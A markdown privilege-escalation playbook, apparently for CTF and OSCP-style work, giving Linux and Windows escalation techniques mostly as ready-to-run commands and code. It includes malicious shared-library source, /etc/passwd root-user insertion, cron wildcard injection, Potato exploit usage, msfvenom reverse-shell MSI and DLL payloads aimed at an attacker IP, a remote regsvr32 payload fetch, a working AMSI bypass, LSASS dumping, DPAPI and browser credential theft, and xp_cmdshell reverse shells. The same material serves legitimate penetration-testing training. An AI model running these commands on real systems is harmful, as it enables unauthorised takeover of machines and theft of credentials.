# Privilege escalation playbook - Linux + Windows + AD

Route here from `boot2root-playbook.md` Phase 5. Method: run the automated enumerator
first, then work the manual checklist ONE vector at a time, looking up each primitive
(GTFOBins for Linux binaries, LOLBAS for Windows). Reuse every credential everywhere.
Pull the exact technique from the user's field-manual notes and the corpus:
`prior-art-query.py --corpus ~/.parvsec/prior-art/notes --keyword "<sudo|SUID|SeImpersonate|kerberoast>" --top 6`.

---

## Quick-reference: which tool for which vector

| Vector / Situation | Tool / Binary | Platform |
|---|---|---|
| sudo misconfiguration | GTFOBins lookup | Linux |
| SUID/SGID abuse | GTFOBins lookup, ltrace, strace | Linux |
| Capabilities | getcap, python3/perl/ruby with cap_setuid | Linux |
| Cron job hijack | pspy, writable script replacement | Linux |
| Writable /etc/passwd | openssl passwd, echo >> | Linux |
| PATH hijack | export PATH=/tmp:$PATH | Linux |
| NFS no_root_squash | mount + chmod +s | Linux |
| Docker/LXD group | docker run / lxc init | Linux |
| Kernel exploit | DirtyCow, DirtyPipe, PwnKit, OverlayFS | Linux |
| Shared object injection | strace (missing .so), gcc -shared | Linux |
| Python/Perl library hijack | sys.path / @INC writable dir | Linux |
| Group privesc (disk/video/adm/lxc) | debugfs, /dev/fb0, grep /var/log | Linux |
| Systemd timer/service abuse | systemctl, find -writable | Linux |
| ld.so.conf writable | ldconfig | Linux |
| D-Bus exploitation | busctl, gdbus | Linux |
| Token privesc (SeImpersonate) | Potato family, PrintSpoofer | Windows |
| Service misconfiguration | accesschk, sc config | Windows |
| AlwaysInstallElevated | msiexec, msfvenom MSI | Windows |
| Stored creds (cmdkey/registry) | cmdkey, reg query, runas /savecred | Windows |
| Scheduled task/autorun hijack | schtasks, icacls, replace binary | Windows |
| UAC bypass | fodhelper.exe, registry | Windows |
| Potato family (detailed) | JuicyPotato/PrintSpoofer/GodPotato | Windows |
| PrintNightmare | CVE-2021-1675 exploit, rpcdump.py | Windows |
| HiveNightmare / SeriousSAM | icacls, shadow copy, secretsdump | Windows |
| DPAPI credential extraction | mimikatz dpapi, SharpDPAPI | Windows |
| LAPS password read | Get-ADComputer, netexec -M laps | Windows |
| Named pipe impersonation | pipeserverimpersonate, custom .exe | Windows |
| MSSQL to RCE | xp_cmdshell, OLE, CLR assembly | Windows |
| AppLocker/AMSI/CLM bypass | installutil, msbuild, AMSI patch | Windows |
| DLL search order hijack | ProcMon, msfvenom -f dll | Windows |
| Credential Manager / Vault | vaultcmd, cmdkey, runas /savecred | Windows |
| Kerberoasting | GetUserSPNs.py, hashcat -m 13100 | AD |
| AS-REP roasting | GetNPUsers.py, hashcat -m 18200 | AD |
| ACL abuse | BloodHound edges, dacledit, rpcclient | AD |
| Delegation abuse | getST.py, rbcd.py, SpoolSample | AD |
| ADCS ESC1-8 | certipy-ad find + req + auth | AD |
| DCSync / Golden Ticket | secretsdump.py, ticketer.py | AD |

---

## LINUX

### Automated enumeration (always run first)
```bash
# LinPEAS - comprehensive enumeration
curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh

# pspy - monitor processes without root (catches cron, services, other users)
./pspy64 -pf -i 1000    # -pf = print commands + file events
```

### Manual checklist (each row = a distinct vector)

**1. sudo -l** (the #1 vector, check this FIRST):
```bash
sudo -l
# NOPASSWD entries -> GTFOBins (https://gtfobins.github.io/)
# Common wins:
sudo vim -c ':!/bin/bash'
sudo find / -exec /bin/bash \;
sudo python3 -c 'import os; os.system("/bin/bash")'
sudo awk 'BEGIN {system("/bin/bash")}'
sudo env /bin/bash
sudo nmap --interactive    # older nmap: !sh
sudo less /etc/shadow      # then !bash
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash

# LD_PRELOAD in env_keep -> instant root:
# 1. Write a malicious .so:
cat > /tmp/pe.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
void _init() { unsetenv("LD_PRELOAD"); setuid(0); system("/bin/bash -p"); }
EOF
gcc -shared -fPIC -nostartfiles -o /tmp/pe.so /tmp/pe.c
# 2. Run any allowed sudo command with LD_PRELOAD:
sudo LD_PRELOAD=/tmp/pe.so <allowed_command>

# LD_LIBRARY_PATH in env_keep -> same idea, replace a library the command loads
```

**2. SUID / SGID binaries**:
```bash
find / -perm -4000 -type f 2>/dev/null   # SUID
find / -perm -2000 -type f 2>/dev/null   # SGID

# Unusual SUID -> GTFOBins. Common wins:
# SUID bash: /bin/bash -p
# SUID python: python3 -c 'import os; os.execvp("/bin/bash", ["-p"])'
# SUID cp: cp /etc/passwd /tmp/p; edit; cp /tmp/p /etc/passwd
# SUID pkexec: PwnKit (CVE-2021-4034)

# Custom SUID binary -> ltrace/strace it, look for:
# - relative path calls (PATH hijack)
# - writable library paths (LD_LIBRARY_PATH)
# - calls to system() with unsanitized input
ltrace ./custom_suid 2>&1 | grep -E 'system|exec|popen'
strace -f ./custom_suid 2>&1 | grep -E 'execve|open'
```

**3. Capabilities**:
```bash
getcap -r / 2>/dev/null

# cap_setuid on python/perl/ruby = instant root:
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# cap_dac_read_search = read any file:
# Use tar, openssl, or the binary to read /etc/shadow

# cap_net_raw = packet capture (credential sniffing)
# cap_sys_admin = mount, BPF (container escape)
# cap_sys_ptrace = inject into root processes
```

**4. Cron jobs**:
```bash
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/
crontab -l
# pspy catches cron jobs you can't see in config files

# World-writable script run by root cron:
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /path/to/script.sh
# Wait for cron, then: /tmp/rootbash -p

# Wildcard injection (root cron runs: tar czf /backup.tar.gz /var/www/*)
cd /var/www/
echo "" > "--checkpoint=1"
echo "" > "--checkpoint-action=exec=sh pe.sh"
echo 'cp /bin/bash /tmp/rb && chmod +s /tmp/rb' > pe.sh

# Relative PATH in cron (PATH=/home/user:...):
echo '#!/bin/bash\ncp /bin/bash /tmp/rb && chmod +s /tmp/rb' > /home/user/scriptname
chmod +x /home/user/scriptname
```

**5. Writable sensitive files**:
```bash
# /etc/passwd writable -> add a root user:
openssl passwd -1 -salt xyz password123
echo 'newroot:$1$xyz$hash:0:0:root:/root:/bin/bash' >> /etc/passwd
su newroot   # password123

# /etc/shadow readable -> crack:
unshadow /etc/passwd /etc/shadow > hashes.txt
john hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt

# Writable systemd unit / service binary run as root:
echo -e '[Service]\nExecStart=/bin/bash -c "cp /bin/bash /tmp/rb && chmod +s /tmp/rb"' > /etc/systemd/system/svc.service
systemctl daemon-reload && systemctl start svc
```

**6. PATH hijack**:
```bash
# A root-owned script/SUID binary calls 'service', 'ifconfig', etc. by relative name
# AND you have a writable dir early in PATH:
echo '#!/bin/bash\n/bin/bash -p' > /tmp/service
chmod +x /tmp/service
export PATH=/tmp:$PATH
# Run the vulnerable script/binary
```

**7. NFS no_root_squash**:
```bash
cat /etc/exports   # look for no_root_squash
# From your attacker machine (as root):
mount -t nfs target:/share /mnt
cp /bin/bash /mnt/rootbash
chmod +s /mnt/rootbash
# On target: /share/rootbash -p
```

**8. Docker / LXD group membership**:
```bash
# docker group = root
docker run -v /:/hostfs -it alpine chroot /hostfs /bin/bash

# lxd group = root
lxc init ubuntu:18.04 privesc -c security.privileged=true
lxc config device add privesc host-root disk source=/ path=/mnt/root
lxc start privesc
lxc exec privesc /bin/bash
# Host filesystem at /mnt/root
```

**9. Kernel exploits** (last resort, can crash the box):
```bash
uname -a && cat /etc/os-release
# Search:
searchsploit linux kernel $(uname -r | cut -d'-' -f1)

# Big ones:
# DirtyCow (CVE-2016-5195) - kernel < 4.8.3
# DirtyPipe (CVE-2022-0847) - kernel 5.8-5.16.10
# PwnKit (CVE-2021-4034) - polkit pkexec, most distros until 2022
# OverlayFS (CVE-2021-3493) - Ubuntu kernels
# GameOver(lay) (CVE-2023-2640) - Ubuntu 23.04
```

**10. Stored credentials** (always check):
```bash
cat ~/.bash_history
find / -name "*.bak" -o -name "*.old" -o -name "*.conf" 2>/dev/null | head -20
find / -name ".git" -type d 2>/dev/null
grep -rli "password\|passwd\|pass=" /var/www/ /opt/ /home/ 2>/dev/null | head -20
cat /var/backups/*.gz 2>/dev/null | zgrep -i pass
ls -la ~/.ssh/    # private keys
env | grep -i pass
cat /var/log/auth.log 2>/dev/null | grep -i "password"
# MySQL: cat ~/.my.cnf /etc/mysql/debian.cnf
# PostgreSQL: cat ~/.pgpass
```

**11. Internal services**:
```bash
ss -tlnp | grep 127.0.0.1
# Root service on localhost only? Tunnel + exploit:
ssh -L 8080:127.0.0.1:8080 user@target
# Common: MySQL/Redis/memcached/admin panels on 127.0.0.1
```

**12. Shared object injection (SUID with missing .so)**:
```bash
# Find SUID binaries loading missing shared objects:
strace ./suid_binary 2>&1 | grep "No such file"
# If it loads from a writable path, write a malicious .so:
cat > /tmp/malicious.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
void _init() {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
EOF
gcc -shared -fPIC -nostartfiles -o /writable/path/missing.so /tmp/malicious.c

# Gotcha: the binary must search in a dir you can write to BEFORE it finds
# the real .so (or the .so truly doesn't exist). Check the search order:
strace ./suid_binary 2>&1 | grep "open.*\.so"
# Also check: ldd ./suid_binary (but ldd on SUID is unreliable, strace is better)

# Works on: any SUID binary that dlopen()s or implicitly links a .so from a
# user-writable prefix (common in custom CTF binaries, rare in stock packages)
```

**13. Python/Perl library hijack**:
```bash
# If root runs a python script and you can write to a dir in sys.path:
python3 -c 'import sys; print("\n".join(sys.path))'
# Check writability of each path. '' (empty string) = current directory!
# If the script is run from a dir you control, '' in sys.path means you win.

# Create a malicious module with the same name as an imported one:
# Example: script does "import requests" and sys.path includes a writable dir
cat > /writable/path/requests.py << 'EOF'
import os
os.system("/bin/bash -p")
EOF
# Wait for root to run the script, or trigger it (cron, web, etc.)

# Perl equivalent: check @INC for writable dirs:
perl -e 'print join("\n", @INC)'
# Write a malicious .pm to a writable dir that appears before the real module

# Gotcha: Python 3.x does NOT include '' (CWD) in sys.path by default when
# running a script directly, but DOES include it in interactive mode and some
# embedded interpreters. Python 2.x always includes CWD.
# Also check PYTHONPATH if env_keep preserves it across sudo.
```

**14. Group-based privesc** (disk, video, adm, lxc, etc.):
```bash
id    # check all groups

# disk group -> raw disk read (bypass all filesystem permissions):
debugfs /dev/sda1 -R 'cat /root/root.txt'
debugfs /dev/sda1 -R 'cat /etc/shadow'
# Or dump the whole disk: dd if=/dev/sda1 | strings | grep -i password

# video group -> framebuffer screen capture:
cat /dev/fb0 > /tmp/screen.raw
# Get resolution: cat /sys/class/graphics/fb0/virtual_size   # e.g. 1920,1080
# Convert: ffmpeg -f rawvideo -pix_fmt bgra -s 1920x1080 -i /tmp/screen.raw screenshot.png
# Useful if a root user has an open terminal with credentials visible

# adm group -> read all logs for credentials:
grep -rli password /var/log/
grep -rli "password\|secret\|token\|key" /var/log/ 2>/dev/null | head -20
cat /var/log/apache2/access.log | grep -i "pass\|token"    # creds in GET params

# lxc/lxd group -> see vector #8 above (full root via container)

# shadow group -> read /etc/shadow directly (then crack):
cat /etc/shadow

# Gotcha: "disk" group is instant root on most distros but often overlooked
# by automated tools. Always check "id" output manually.
```

**15. Systemd timer/service abuse**:
```bash
# Find writable .service or .timer files:
find / -writable -name "*.service" -o -name "*.timer" 2>/dev/null
# Also check if the ExecStart binary in a root service is writable:
systemctl list-units --type=service --state=running | grep -v session
systemctl cat <service_name>    # read the unit file, check ExecStart path
ls -la /path/to/ExecStart/binary

# Writable timer: change OnCalendar to run sooner, point at your payload
# Writable service: replace ExecStart with your reverse shell or SUID bash
# Writable ExecStart binary: replace the binary itself

# List all timers (active and inactive):
systemctl list-timers --all

# Check for user-level units (might run as a more privileged user in edge cases):
find /etc/systemd/ /usr/lib/systemd/ /run/systemd/ -writable 2>/dev/null

# Gotcha: after modifying a unit file you need "systemctl daemon-reload"
# before the change takes effect (or wait for the daemon to reload itself).
# Also: some CTF boxes use custom systemd services as the intended path.
```

**16. /etc/ld.so.conf writable (or /etc/ld.so.conf.d/)**:
```bash
# If you can write to /etc/ld.so.conf or drop a file in /etc/ld.so.conf.d/:
ls -la /etc/ld.so.conf /etc/ld.so.conf.d/

# Add a dir you control to the library search path:
echo "/tmp/evil" >> /etc/ld.so.conf
# Or: echo "/tmp/evil" > /etc/ld.so.conf.d/evil.conf
mkdir /tmp/evil

# Write a malicious shared library (e.g. override libc function):
cat > /tmp/hijack.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
static void inject() __attribute__((constructor));
void inject() {
    if (getuid() == 0) {
        system("cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash");
    }
}
EOF
gcc -shared -fPIC -o /tmp/evil/libevil.so /tmp/hijack.c

# Refresh the linker cache (need write to /etc/ld.so.conf but NOT root for ldconfig):
ldconfig    # if you can run it; otherwise wait for a root process to trigger it

# Gotcha: you need ldconfig to run (as root) after your change for it to take effect.
# Some services restart periodically and trigger ldconfig. Also note that glibc
# ignores ld.so.conf for SUID binaries (AT_SECURE), so this won't help with SUID targets.
# Best for: root cron scripts, root services, any non-SUID root-run binary.
```

**17. D-Bus exploitation**:
```bash
# Enumerate D-Bus system services (these run as root or other privileged users):
busctl list
busctl list --acquired    # only services that claimed a name

# Introspect a service to find callable methods:
busctl introspect org.freedesktop.PolicyKit1 /org/freedesktop/PolicyKit1/Authority

# Common exploitable patterns:
# 1. PolicyKit (polkit) - check for pkexec (already covered as PwnKit in #9)
# 2. PackageKit - install arbitrary packages without auth on some configs:
busctl call org.freedesktop.PackageKit /org/freedesktop/PackageKit \
    org.freedesktop.PackageKit.Transaction InstallPackages "bas" 0 1 "package-name"

# 3. Custom D-Bus services with permissive policies (no auth_admin):
find /etc/dbus-1/ /usr/share/dbus-1/ -name "*.conf" 2>/dev/null | \
    xargs grep -l "allow" 2>/dev/null
# Look for <allow send_destination="..."/> without <check ...> or <deny ...>

# gdbus alternative (sometimes available when busctl is not):
gdbus introspect --system --dest org.freedesktop.PolicyKit1 \
    --object-path /org/freedesktop/PolicyKit1/Authority

# Gotcha: D-Bus privesc is rare in CTFs but does appear on harder HTB boxes.
# The usual pattern: a custom service runs as root, exposes a method over D-Bus
# with a permissive policy, and you call it to execute commands.
```

---

## WINDOWS

### Automated enumeration
```powershell
# WinPEAS
.\winPEASx64.exe

# Quick manual recon:
whoami /priv
whoami /all
whoami /groups
systeminfo
net user
net localgroup administrators
```

### Manual checklist

**1. Token privileges** (the #1 Windows vector):
```powershell
whoami /priv
# SeImpersonatePrivilege / SeAssignPrimaryTokenPrivilege -> Potato family:
# JuicyPotato (Server 2016/2019), PrintSpoofer (Server 2019+), GodPotato (universal)
.\GodPotato.exe -cmd "cmd /c whoami > C:\temp\whoami.txt"
.\PrintSpoofer.exe -i -c "cmd /c type C:\Users\Administrator\Desktop\root.txt"

# SeBackupPrivilege -> read anything:
robocopy /b C:\Users\Administrator\Desktop C:\temp root.txt
# Or: reg save HKLM\SAM C:\temp\sam && reg save HKLM\SYSTEM C:\temp\system
# Then: secretsdump.py -sam sam -system system LOCAL

# SeDebugPrivilege -> dump LSASS:
procdump.exe -ma lsass.exe lsass.dmp
# Then: pypykatz lsa minidump lsass.dmp
```

**2. Service misconfigurations**:
```powershell
# Unquoted service path with writable dir:
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows" | findstr /i /v """
# If path = C:\Program Files\Some App\service.exe -> drop C:\Program.exe

# Weak service permissions (can reconfigure):
accesschk.exe /accepteula -uwcqv "Everyone" *    # or specific user
sc qc <service>
sc config <service> binpath="C:\temp\reverse.exe"
sc stop <service> && sc start <service>

# DLL hijacking (service loads a missing DLL from writable dir):
# Process Monitor -> filter on NAME NOT FOUND + .dll
# Drop malicious DLL in that path
```

**3. AlwaysInstallElevated**:
```powershell
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# Both = 1 -> generate malicious MSI:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=x LPORT=y -f msi > evil.msi
msiexec /quiet /qn /i evil.msi
```

**4. Stored credentials**:
```powershell
cmdkey /list                                # saved creds
runas /savecred /user:admin cmd.exe         # use saved creds

# Registry:
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "password"
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s   # PuTTY saved sessions

# Files:
findstr /si "password" *.txt *.xml *.ini *.config
type C:\Windows\Panther\unattend.xml          # install creds
type C:\inetpub\wwwroot\web.config            # connection strings
dir /s *cpassword* 2>nul                      # Group Policy Preferences

# SAM + SYSTEM from backup:
copy C:\Windows\Repair\SAM C:\temp\
copy C:\Windows\Repair\SYSTEM C:\temp\
# Or from shadow copies: vssadmin list shadows
```

**5. Scheduled tasks / autoruns**:
```powershell
schtasks /query /fo LIST /v | findstr /i "task to run\|run as user"
# Writable binary in a SYSTEM-level scheduled task -> replace it

# Autoruns:
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
# Writable path in an admin/SYSTEM autorun -> replace binary
```

**6. UAC bypass** (if medium-integrity admin):
```powershell
# fodhelper.exe method:
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe" /f
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /t REG_SZ /f
fodhelper.exe   # spawns elevated cmd
```

**7. Potato family (full reference, version-specific selection)**:
```powershell
# All Potatoes require SeImpersonatePrivilege (service accounts, IIS/MSSQL typically have it).
# Check: whoami /priv | findstr SeImpersonate

# ---- Which Potato for which Windows version ----
#
# JuicyPotato:
#   Works on: Windows 7, Server 2008, Server 2012, Server 2016, Win10 pre-1809
#   Requires: a valid CLSID for the target OS (ohpe/juicy-potato has a list)
#   Fails on: Windows 10 1809+, Server 2019+ (DCOM hardening blocks it)
#   Usage:
.\JuicyPotato.exe -l 1337 -p C:\temp\rev.exe -t * -c "{CLSID}"
#   Gotcha: you MUST use a CLSID that exists on the target OS. Wrong CLSID = silent fail.
#   Find CLSIDs: https://github.com/ohpe/juicy-potato/blob/master/CLSID/README.md

# RoguePotato:
#   Works on: Server 2019+, Win10 1809+
#   Requires: a machine you control to catch the OXID redirect (or socat on the target)
#   Usage (attacker machine runs socat, or use the built-in redirect):
.\RoguePotato.exe -r ATTACKER_IP -e "C:\temp\rev.exe" -l 9999

# PrintSpoofer:
#   Works on: Server 2019+, Win10 1809+
#   Simplest option for modern Windows. Abuses print spooler named pipe impersonation.
.\PrintSpoofer.exe -i -c "cmd /c whoami"
.\PrintSpoofer.exe -i -c "C:\temp\rev.exe"
#   Gotcha: requires the Spooler service to be running (it usually is)

# SweetPotato:
#   Works on: broad Windows support (combines multiple techniques)
.\SweetPotato.exe -e EfsRpc -p C:\temp\rev.exe

# GodPotato:
#   Works on: any Windows with .NET 4.x (practically universal)
#   Simplest to use, most portable. Use this as your default unless it fails.
.\GodPotato.exe -cmd "cmd /c whoami"
.\GodPotato.exe -cmd "C:\temp\rev.exe"
#   Gotcha: needs .NET 4.x runtime. Check: dir C:\Windows\Microsoft.NET\Framework64\v4*

# EfsPotato:
#   Works on: most Windows versions with EFS enabled
#   Compile and run (needs .NET):
.\EfsPotato.exe whoami

# ---- Decision tree ----
# 1. Try GodPotato first (broadest compatibility, simplest)
# 2. If no .NET 4.x: PrintSpoofer on Server 2019+ / Win10 1809+
# 3. If Server 2016 or earlier: JuicyPotato with correct CLSID
# 4. If PrintSpoofer fails (Spooler disabled): RoguePotato or SweetPotato
```

**8. PrintNightmare (CVE-2021-1675 / CVE-2021-34527)**:
```powershell
# Remote code execution via Windows Print Spooler. Patched July 2021.
# Affects: Windows 7 through Server 2019 (unpatched)

# Check if vulnerable (from attack box):
rpcdump.py @TARGET_IP | grep MS-RPRN
# If MS-RPRN is exposed, the spooler is running and potentially vulnerable

# Check if patched (on target, if you have shell):
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\HotFix\*" 2>$null

# Exploit (cube0x0 variant, adds a new local admin):
# 1. Host a malicious DLL on your SMB share:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATK_IP LPORT=4444 -f dll > adduser.dll
# Set up SMB: smbserver.py share /path/to/dll/ -smb2support
# 2. Trigger:
python3 CVE-2021-1675.py domain.local/user:pass@TARGET_IP '\\ATK_IP\share\adduser.dll'

# Local variant (SharpPrintNightmare, if you already have a shell):
.\SharpPrintNightmare.exe "C:\temp\adduser.dll"

# Gotcha: many CTF boxes are intentionally unpatched for this. Always check.
# The DLL executes as SYSTEM. If the box is domain-joined, you own it.
```

**9. HiveNightmare / SeriousSAM (CVE-2021-36934)**:
```powershell
# Windows 10 builds 1809 through 21H1 (unpatched): SAM, SYSTEM, SECURITY
# are readable by BUILTIN\Users due to permissive shadow copy ACLs.

# Check if vulnerable:
icacls C:\Windows\System32\config\SAM
# Vulnerable if you see: BUILTIN\Users:(I)(RX) or similar read access

# Method 1: Copy from Volume Shadow Copy (most reliable):
# List shadow copies:
vssadmin list shadows
# Copy SAM + SYSTEM:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM C:\temp\SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\temp\SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SECURITY C:\temp\SECURITY

# Method 2: Using HiveNightmare.exe (creates shadow copy if needed):
.\HiveNightmare.exe

# Extract hashes on attack box:
secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL
# Then pass-the-hash or crack

# Gotcha: shadow copies must exist. If none exist and you can't create them,
# this won't work. Check with: vssadmin list shadows
# On HTB/CTF, shadow copies are usually pre-created.
```

**10. DPAPI credential extraction**:
```powershell
# DPAPI protects saved browser passwords, Wi-Fi keys, RDP creds, and more.
# If you have a user's session (or their password + SID), you can decrypt.

# Find DPAPI-protected credential files:
dir /s /a C:\Users\*\AppData\*\Microsoft\Credentials\* 2>nul
dir /s /a C:\Users\*\AppData\*\Microsoft\Protect\* 2>nul

# Mimikatz (if you can run it):
# List vaults:
mimikatz# vault::list
# Decrypt a credential blob:
mimikatz# dpapi::cred /in:C:\Users\user\AppData\Local\Microsoft\Credentials\<GUID>
# If you need the master key:
mimikatz# dpapi::masterkey /in:C:\Users\user\AppData\Roaming\Microsoft\Protect\<SID>\<GUID> /password:KnownPassword

# SharpDPAPI (C# alternative, often bypasses AV better):
.\SharpDPAPI.exe triage                    # show all decryptable creds
.\SharpDPAPI.exe credentials /password:KnownPassword  # decrypt with known password

# Browser passwords specifically (SharpChromium / SharpWeb):
.\SharpChromium.exe logins
.\SharpWeb.exe all

# Gotcha: you need either the user's plaintext password, their DPAPI master key,
# or a domain backup key (domain controller). In a CTF, you often have one of these.
```

**11. LAPS (Local Administrator Password Solution)**:
```powershell
# LAPS stores randomized local admin passwords in AD, readable by authorized users.
# If your compromised user can read the LAPS attribute, you get the local admin password.

# PowerShell (on a domain-joined box with RSAT):
Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd, ms-Mcs-AdmPwdExpirationTime | `
    Where-Object { $_."ms-Mcs-AdmPwd" -ne $null } | `
    Select-Object Name, ms-Mcs-AdmPwd

# LAPS v2 (Windows LAPS, newer):
Get-LapsADPassword -Identity TARGET_COMPUTER -AsPlainText

# From Linux (netexec / crackmapexec):
netexec ldap DC_IP -u user -p pass -M laps
# Or: netexec smb DC_IP -u user -p pass -M laps

# With ldapsearch:
ldapsearch -x -H ldap://DC_IP -b "dc=domain,dc=local" -D "user@domain.local" -w "pass" \
    "(ms-Mcs-AdmPwd=*)" ms-Mcs-AdmPwd

# Once you have the password, use it:
netexec smb TARGET_IP -u Administrator -p 'LAPSpassword'
evil-winrm -i TARGET_IP -u Administrator -p 'LAPSpassword'

# Gotcha: LAPS passwords expire. If the password doesn't work, it may have rotated.
# Check ms-Mcs-AdmPwdExpirationTime. Also: not all domain users can read LAPS;
# BloodHound shows who has ReadLAPSPassword rights.
```

**12. Named pipe impersonation**:
```powershell
# If you can create a named pipe and trick a privileged service/user into connecting,
# you can impersonate their token.

# This is the underlying mechanism behind all Potato attacks, but can also be used
# standalone when a custom service connects to a user-controllable named pipe.

# Check for named pipes:
[System.IO.Directory]::GetFiles("\\.\pipe\")
# Or: pipelist.exe (Sysinternals)

# Create a named pipe server that impersonates clients (C# / PowerShell):
# Tools: pipeserverimpersonate.exe, or write a custom one
# The pipe name must match what the privileged service tries to connect to

# Common scenario in CTF: a service or scheduled task connects to a named pipe
# that doesn't exist yet. Create it first, wait for the connection, impersonate.

# PrintSpoofer is essentially a refined named pipe impersonation attack
# (it creates \\.\pipe\spoolss and tricks the Spooler into connecting)

# Gotcha: named pipe impersonation requires SeImpersonatePrivilege.
# Service accounts (IIS AppPool, NETWORK SERVICE, MSSQL) have it by default.
```

**13. MSSQL to RCE**:
```powershell
# If you have SA or sysadmin access on MSSQL, you can execute OS commands.

# Connect (from attack box):
# impacket: mssqlclient.py domain/user:pass@TARGET_IP -windows-auth
# sqsh: sqsh -S TARGET_IP -U sa -P password

# Enable and use xp_cmdshell (the classic method):
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'type C:\Users\Administrator\Desktop\root.txt';
EXEC xp_cmdshell 'powershell -e <base64_revshell>';

# If xp_cmdshell is blocked or monitored, use OLE Automation:
EXEC sp_configure 'Ole Automation Procedures', 1; RECONFIGURE;
DECLARE @output INT;
EXEC sp_OACreate 'WScript.Shell', @output OUT;
EXEC sp_OAMethod @output, 'Run', NULL, 'cmd /c whoami > C:\temp\out.txt';

# CLR assembly (compile C# into a DLL, load it into SQL Server):
# This is the stealthiest method but more complex to set up.
# CREATE ASSEMBLY [evil] FROM 0x... WITH PERMISSION_SET = UNSAFE;

# MSSQL linked server abuse (lateral movement through trust chains):
# Enumerate linked servers:
EXEC sp_linkedservers;
SELECT * FROM openquery([LINKED_SERVER], 'SELECT @@servername');
# Execute on linked server:
EXEC ('EXEC xp_cmdshell ''whoami''') AT [LINKED_SERVER];
# Double-hop (linked -> linked):
EXEC ('EXEC (''EXEC xp_cmdshell ''''whoami'''''') AT [SECOND_LINK]') AT [FIRST_LINK];

# Gotcha: MSSQL service usually runs as a service account, not SYSTEM.
# You may need to escalate further after getting code execution.
# Check: EXEC xp_cmdshell 'whoami /priv';  (SeImpersonate -> Potato)
```

**14. AppLocker / AMSI / CLM bypass**:
```powershell
# ---- AppLocker bypass ----
# Default rules often whitelist C:\Windows\ recursively. Writable subdirs:
C:\Windows\Tasks\
C:\Windows\Temp\
C:\Windows\tracing\
C:\Windows\Registration\CRMLog\
C:\Windows\System32\FxsTmp\
C:\Windows\System32\com\dmp\
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys\
C:\Windows\System32\spool\drivers\color\
# Copy your tool there and run it:
copy C:\temp\evil.exe C:\Windows\Tasks\evil.exe
C:\Windows\Tasks\evil.exe

# Alternate execution via LOLBins (Living Off The Land):
# MSBuild:
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe C:\temp\payload.xml
# InstallUtil:
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U C:\temp\payload.dll
# Regsvr32 (network-based, bypasses most AppLocker):
regsvr32 /s /n /u /i:http://ATK_IP/payload.sct scrobj.dll

# ---- AMSI bypass (must run before loading offensive tools) ----
# Reflection-based patch (obfuscate in practice; AV signatures target these):
$a=[Ref].Assembly.GetTypes();ForEach($b in $a){if($b.Name -like "*iUtils"){$c=$b}};$d=$c.GetFields('NonPublic,Static');ForEach($e in $d){if($e.Name -like "*Context"){$f=$e}};$g=[System.Runtime.InteropServices.Marshal]::AllocHGlobal(9076);$f.SetValue($null,$g)
# If that's flagged, try Matt Graeber's one-liner variants or amsi.fail for fresh bypasses

# ---- Constrained Language Mode (CLM) bypass ----
# Check current mode:
$ExecutionContext.SessionState.LanguageMode
# If "ConstrainedLanguage": .NET methods, Add-Type, and most offensive cmdlets are blocked.

# Bypass via LOLBins (execute outside of PowerShell):
# Use MSBuild, InstallUtil, or cscript/wscript with a .js/.vbs payload
# Or: use PowerShell v2 (if installed, it has no CLM):
powershell -version 2 -c "$ExecutionContext.SessionState.LanguageMode"
# Gotcha: PowerShell v2 is removed on newer Windows but present on many CTF boxes.

# Gotcha: AMSI bypasses get signatured quickly. Always check amsi.fail for the
# latest working variant. In OSCP, you can often avoid AMSI entirely by using
# compiled C# tools (SharpUp, SharpHound) instead of PowerShell scripts.
```

**15. DLL search order hijacking (detailed)**:
```powershell
# Windows DLL search order (for desktop apps, not UWP):
# 1. Application directory
# 2. System directory (C:\Windows\System32)
# 3. 16-bit system directory
# 4. Windows directory
# 5. Current directory
# 6. PATH environment variable directories

# Methodology:
# 1. Run Process Monitor with filters:
#    - Result = NAME NOT FOUND
#    - Path ends with .dll
#    - Process Name = target.exe
# 2. Look for DLLs searched in writable directories BEFORE a hit

# Generate malicious DLL:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATK_IP LPORT=4444 -f dll -o evil.dll
# Or compile a custom DLL that proxies to the real one (DLL proxying):
# This avoids crashing the app. Tools: SharpDLLProxy, DLLirant

# Common hijackable scenarios in CTF:
# - Service loads a plugin DLL from its install dir (which is writable)
# - App in C:\Program Files\CustomApp\ with weak ACLs on the folder
